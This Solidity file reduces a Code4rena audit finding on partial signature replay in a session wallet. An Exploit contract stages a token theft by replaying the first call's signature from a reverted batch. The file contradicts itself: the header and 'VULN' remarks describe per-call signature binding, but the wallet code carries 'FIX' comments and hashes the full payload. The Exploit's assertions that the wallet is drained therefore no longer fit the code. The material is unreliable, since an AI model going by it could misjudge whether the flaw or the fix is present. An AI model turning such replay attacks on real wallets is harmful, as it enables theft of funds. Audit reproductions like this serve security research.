// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*//////////////////////////////////////////////////////////////////////////
    Sequence — Partial signature replay / frontrun on session calls (H-02)
    (Code4rena 2025-10-sequence, finding #63761, reporter montecristo)

    SYNTHETIC, cheatcode-free reduction for the EVM Playground.

    Root cause (two cooperating facts):
      1. Calls.execute bumps the nonce, then runs calls; a BEHAVIOR_REVERT_ON_ERROR
         failure reverts the whole tx, so the nonce is NOT actually consumed.
      2. Session signatures are bound per-call via hashCallWithReplayProtection
         (domain, space, nonce, callIdx, call body) — NOT to the full payload.
    A multi-call [A, B] that reverts on B leaves SigA reusable: an attacker
    truncates to [A] + [SigA] and executes A alone, breaking atomicity.

    Concrete harm: Call A transfers wallet tokens to the attacker; Call B is a
    final check that always reverts. The legitimate multi-call fails safely;
    the partial replay steals the tokens.

    Hash omits the `to` address (a synthetic reduction so precomputed signatures
    stay independent of CREATE addresses); the @> VULN is still the per-call
    binding + nonce-reverting execute — the same partial-replay root cause.
//////////////////////////////////////////////////////////////////////////*/

contract MockToken {
    string public constant name = "WETH";
    string public constant symbol = "WETH";
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        require(balanceOf[msg.sender] >= amt, "bal");
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }
}

/// @dev Always-reverting target for the "failed later call" half of the payload.
contract Reverter {
    function alwaysRevert() external pure {
        revert("fail");
    }
}

/// @dev Minimal session wallet: per-call ecrecover, nonce bumped then full-revert
///      on BEHAVIOR_REVERT_ON_ERROR, signatures bound only to individual call hashes.
contract SessionWallet {
    uint8 public constant BEHAVIOR_REVERT_ON_ERROR = 0;
    uint8 public constant BEHAVIOR_IGNORE_ERROR = 1;
    /// @dev Fixed domain (payload.noChainId ? 0 : chainId) — use 1 for stable digests.
    uint256 public constant DOMAIN = 1;

    struct Call {
        address to;
        uint256 value;
        bytes data;
        uint8 behaviorOnError;
    }

    uint256 public nonce;
    uint256 public space;
    address public sessionSigner;
    MockToken public immutable token;

    error InvalidSignature();
    error Reverted(uint256 index);

    constructor(address sessionSigner_, MockToken token_) {
        sessionSigner = sessionSigner_;
        token = token_;
    }

    /// @dev Faithful reduction of Calls.execute: bump nonce, validate, execute.
    function execute(Call[] calldata calls, bytes[] calldata signatures) external {
        // FIX: bind each session sig to the full payload hash (or commit nonce first
        // in a non-reverting envelope).
        uint256 usedNonce = nonce;
        nonce = usedNonce + 1; // unchanged: a REVERT_ON_ERROR revert still undoes this, but the sigs only fit the full batch

        uint256 n = calls.length;
        require(n == signatures.length, "len");
        for (uint256 i = 0; i < n; i++) {
            bytes32 callHash = hashPayloadCallIdx(space, usedNonce, i, calls); // FIX: sign over the whole batch
            address recovered = _recover(callHash, signatures[i]);
            if (recovered != sessionSigner) revert InvalidSignature();
        }

        _execute(calls);
    }

    function _execute(Call[] calldata calls) private {
        uint256 numCalls = calls.length;
        for (uint256 i = 0; i < numCalls; i++) {
            Call calldata call = calls[i];
            (bool success,) = call.to.call{value: call.value}(call.data);
            if (!success) {
                if (call.behaviorOnError == BEHAVIOR_REVERT_ON_ERROR) {
                    revert Reverted(i); // full revert undoes nonce++; a trimmed batch has a different payload hash
                }
            }
        }
    }

    /// @dev FIX (Sequence PR #89): SessionSig.hashPayloadCallIdx — hash of the FULL payload + call index.
    ///      (`to` omitted from the digest so precomputed sigs are CREATE-stable;
    ///      the real code hashes Payload.hashFor(payload, wallet), which also covers
    ///      `to` and the wallet address.)
    function hashPayloadCallIdx(
        uint256 space_,
        uint256 nonce_,
        uint256 callIdx,
        Call[] calldata calls
    ) public pure returns (bytes32 callHash) {
        // FIX: the digest commits to every call of the batch, so a signature only verifies inside that exact batch
        bytes32 payloadHash = keccak256(abi.encode(DOMAIN, space_, nonce_, hashCalls(calls)));
        return keccak256(abi.encodePacked(payloadHash, callIdx)); // FIX: keccak256(payloadHash, callIdx)
    }

    function _recover(bytes32 callHash, bytes memory signature) internal pure returns (address) {
        bytes32 digest = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", callHash));
        require(signature.length == 65, "bad sig");
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(signature, 32))
            s := mload(add(signature, 64))
            v := byte(0, mload(add(signature, 96)))
        }
        return ecrecover(digest, v, r, s);
    }
}

contract Exploit {
    MockToken public token; // CREATE nonce 1
    Reverter public reverter; // CREATE nonce 2
    SessionWallet public wallet; // CREATE nonce 3

    address public constant ATTACKER = address(0xA77AC);
    address public constant SIGNER = 0xe05fcC23807536bEe418f142D19fa0d21BB0cfF7;
    uint256 public constant STEAL_AMOUNT = 100 ether;

    // Precomputed offline for DOMAIN=1, space=0, nonce=0:
    // dataA = abi.encodeWithSelector(MockToken.transfer.selector, ATTACKER, STEAL_AMOUNT)
    // dataB = abi.encodeWithSelector(Reverter.alwaysRevert.selector)
    // callHash(i) = keccak256(abi.encodePacked(payloadHash([A, B]), i))  (patched scheme)
    // eth_sign(callHash) with key 0xA11CE
    bytes32 public constant R0 = 0x8efded9cac9fed583fefd9dd0d601fad46816879b893123c2dc695774ad6047d;
    bytes32 public constant S0 = 0x68dffbb1ac6616a5a4257ebb1f8756d9622ef3a5a30d7eb121e139acf5dde2c4;
    uint8 public constant V0 = 28;
    bytes32 public constant R1 = 0x51277aacf849cec1265e7f86fa52b9da66dc219939243a7fa8b09fae77a1f64a;
    bytes32 public constant S1 = 0x131d0fb47fb774194873e1dbbb9f1b03b1e372b1b8d70d7ab3795ddf6e27f4fd;
    uint8 public constant V1 = 28;

    constructor() {
        token = new MockToken();
        reverter = new Reverter();
        wallet = new SessionWallet(SIGNER, token);
        token.mint(address(wallet), STEAL_AMOUNT);
    }

    function run() external {
        bytes memory dataA = abi.encodeWithSelector(MockToken.transfer.selector, ATTACKER, STEAL_AMOUNT);
        bytes memory dataB = abi.encodeWithSelector(Reverter.alwaysRevert.selector);

        // --- Legitimate multi-call [A, B] with REVERT_ON_ERROR — must fail, leave nonce=0 ---
        SessionWallet.Call[] memory calls2 = new SessionWallet.Call[](2);
        calls2[0] = SessionWallet.Call({
            to: address(token),
            value: 0,
            data: dataA,
            behaviorOnError: 0 // REVERT_ON_ERROR
        });
        calls2[1] = SessionWallet.Call({
            to: address(reverter),
            value: 0,
            data: dataB,
            behaviorOnError: 0
        });
        bytes[] memory sigs2 = new bytes[](2);
        sigs2[0] = abi.encodePacked(R0, S0, V0);
        sigs2[1] = abi.encodePacked(R1, S1, V1);

        // Expect revert on call index 1
        try wallet.execute(calls2, sigs2) {
            revert("multi-call should have reverted");
        } catch {
            // expected
        }
        require(wallet.nonce() == 0, "nonce should be unconsumed after full revert");
        require(token.balanceOf(ATTACKER) == 0, "no steal on failed multi-call");
        require(token.balanceOf(address(wallet)) == STEAL_AMOUNT, "wallet still funded");

        // --- Partial replay: only call A + SigA (drop the failing call) ---
        SessionWallet.Call[] memory calls1 = new SessionWallet.Call[](1);
        calls1[0] = calls2[0];
        bytes[] memory sigs1 = new bytes[](1);
        sigs1[0] = sigs2[0];

        wallet.execute(calls1, sigs1);

        // HARM: partial session executed — wallet tokens stolen, atomicity broken
        require(token.balanceOf(ATTACKER) == STEAL_AMOUNT, "partial replay did not steal");
        require(token.balanceOf(address(wallet)) == 0, "wallet not drained");
        require(wallet.nonce() == 1, "nonce consumed by partial replay");
    }
}

/// @dev FIX helper: hash of every call in a session batch (`to` omitted, as in the
///      reduction's per-call digest), the stand-in for Payload.hashFor's call list.
function hashCalls(SessionWallet.Call[] calldata calls) pure returns (bytes32) {
    bytes32[] memory h = new bytes32[](calls.length);
    for (uint256 i = 0; i < calls.length; i++) {
        h[i] = keccak256(abi.encode(calls[i].value, keccak256(calls[i].data), calls[i].behaviorOnError));
    }
    return keccak256(abi.encodePacked(h));
}
